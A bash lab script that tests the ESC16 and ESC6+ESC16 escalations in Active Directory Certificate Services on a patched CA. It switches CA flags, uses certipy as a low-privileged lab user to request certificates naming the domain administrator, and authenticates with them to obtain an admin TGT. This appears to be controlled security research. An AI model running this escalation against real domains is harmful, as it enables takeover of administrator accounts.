#!/usr/bin/env bash
# Item 74: ESC16 on the patched CA, and the ESC6+ESC16 case from item 68.
# The mechanism needs BOTH the 0x4 bit in the policy-module EditFlags and the
# OID in DisableExtensionList. Design:
#   A  list off, bit on, ESC6 on  -> plain User cert: SID extension PRESENT
#   B  list on,  bit on, ESC6 on  -> restart, PROVEN warm:
#        plain: extension ABSENT (ESC16)
#        -upn admin -sid admin: no extension + SAN URL -> TGT admin (ESC6+ESC16)
#        -upn admin (no sid): no extension, no URL -> rejected
#   C  list on,  bit off, ESC6 on -> restart, PROVEN warm: extension PRESENT
#        (proves the 0x4 bit is required, and that B was not a warm-up artefact)
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/74-$BR"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
r3_push_ps
: > "$OUT/run.log"

req_plain() { local out="$1"; shift; kali "rm -f $out.pfx $out.pem $out.der; timeout 180 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User $* -out $out > $out-req.txt 2>&1; echo RC=\$? >> $out-req.txt"; }
wait_warm() { local d=$(( $(date +%s) + 2400 )) i=0
  while [ "$(date +%s)" -lt "$d" ]; do
    i=$((i+1)); req_plain wtest
    if kali "grep -q 'Successfully requested certificate' wtest-req.txt" >/dev/null 2>&1; then
        log "  CA warm at attempt $i"; kali "rm -f wtest.pfx wtest.pem wtest.der"; return 0; fi
    log "  CA cold attempt $i"; sleep 60
  done; return 1; }
issue() { local out="$1"; shift; for i in 1 2 3 4; do req_plain "$out" "$@"; kali "grep -q 'Successfully requested certificate' $out-req.txt" >/dev/null 2>&1 && return 0; sleep 60; done; return 1; }
issue_tpl() { local out="$1" tpl="$2"; shift 2; for i in 1 2 3 4; do req_tpl "$out" "$tpl" "$@"; kali "grep -q 'Successfully requested certificate' $out-req.txt" >/dev/null 2>&1 && return 0; sleep 60; done; return 1; }

# A: list off, bit on, ESC6 on
log "A: list off, module EditFlags 0x35014E, ESC6 on"
set_ca 0x35014E off 74-a | tee -a "$OUT/run.log"
wait_warm || log "  warm wait failed"
issue 74-a1; cert_inspect 74-a1; kali "cat 74-a1-carrier.txt" | tee -a "$OUT/run.log"
log "A2: ESC1-SAN with ESC6 on (separates template effect from flag effect)"
issue_tpl 74-a-esc1 ESC1-SAN -upn administrator@lab.local
issue_tpl 74-a-esc1sid ESC1-SAN -upn administrator@lab.local -sid "$ADMIN_SID"
for n in 74-a-esc1 74-a-esc1sid; do cert_inspect "$n"; kali "cat $n-carrier.txt" | tee -a "$OUT/run.log"; done

# B: list on, bit on, ESC6 on
log "B: list on, module EditFlags 0x35014E, ESC6 on"
set_ca 0x35014E on 74-b | tee -a "$OUT/run.log"
grep -aE 'module_DisableExtensionList_after|certsrv_restart' "$OUT/state-ca-74-b.txt" | tee -a "$OUT/run.log"
wait_warm || log "  warm wait failed"
issue 74-b1
issue 74-b2 -upn administrator@lab.local -sid "$ADMIN_SID"
issue 74-b3 -upn administrator@lab.local
for n in 74-b1 74-b2 74-b3; do cert_inspect "$n"; kali "cat $n-carrier.txt" | tee -a "$OUT/run.log"; done
auth_pfx 74-b2.pfx 74-b2-admin -username administrator -domain lab.local
auth_pfx 74-b3.pfx 74-b3-admin -username administrator -domain lab.local

# C: list on, bit 0x4 OFF, ESC6 on
log "C: list on, module EditFlags 0x35014A (bit 0x4 cleared), ESC6 on"
set_ca 0x35014A on 74-c | tee -a "$OUT/run.log"
grep -aE 'module_EditFlags_hex|module_DisableExtensionList_after|certsrv_restart' "$OUT/state-ca-74-c.txt" | tee -a "$OUT/run.log"
wait_warm || log "  warm wait failed"
issue 74-c1; cert_inspect 74-c1; kali "cat 74-c1-carrier.txt" | tee -a "$OUT/run.log"

# restore the branch module state (ESC6 off, list off)
log "restore module 0x31014E, list off"
set_ca 0x31014E off 74-restore | tail -6 | tee -a "$OUT/run.log"

pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item74 ESC16 + ESC6+ESC16, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  for s in a b c restore; do
    echo "--- state $s ---"; grep -aE 'module_EditFlags_before|module_EditFlags_after|module_EditFlags_hex|module_DisableExtensionList_after|certsrv_restart' "$OUT/state-ca-74-$s.txt" 2>/dev/null
  done
  echo "--- carriers (A PRESENT, A2 esc1/esc1sid, B1 ABSENT, B2 ABSENT+URL, B3 ABSENT, C PRESENT) ---"
  for n in 74-a1 74-a-esc1 74-a-esc1sid 74-b1 74-b2 74-b3 74-c1; do echo "[$n]"; cat "$OUT/kali/$n-carrier.txt" 2>/dev/null; done
  echo "--- ESC6+ESC16 auths ---"
  echo "[B2 -upn -sid, expect TGT]"; summary_auth "$OUT/kali/74-b2-admin.txt"
  echo "[B3 -upn only, expect reject]"; summary_auth "$OUT/kali/74-b3-admin.txt"
  echo "--- issue results ---"; for n in 74-a1 74-b1 74-b2 74-b3 74-c1; do printf '%s: ' "$n"; grep -aE 'Request ID|Successfully|error|Error' "$OUT/kali/$n-req.txt" 2>/dev/null | tr '\n' ' '; echo; done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM74_DONE"
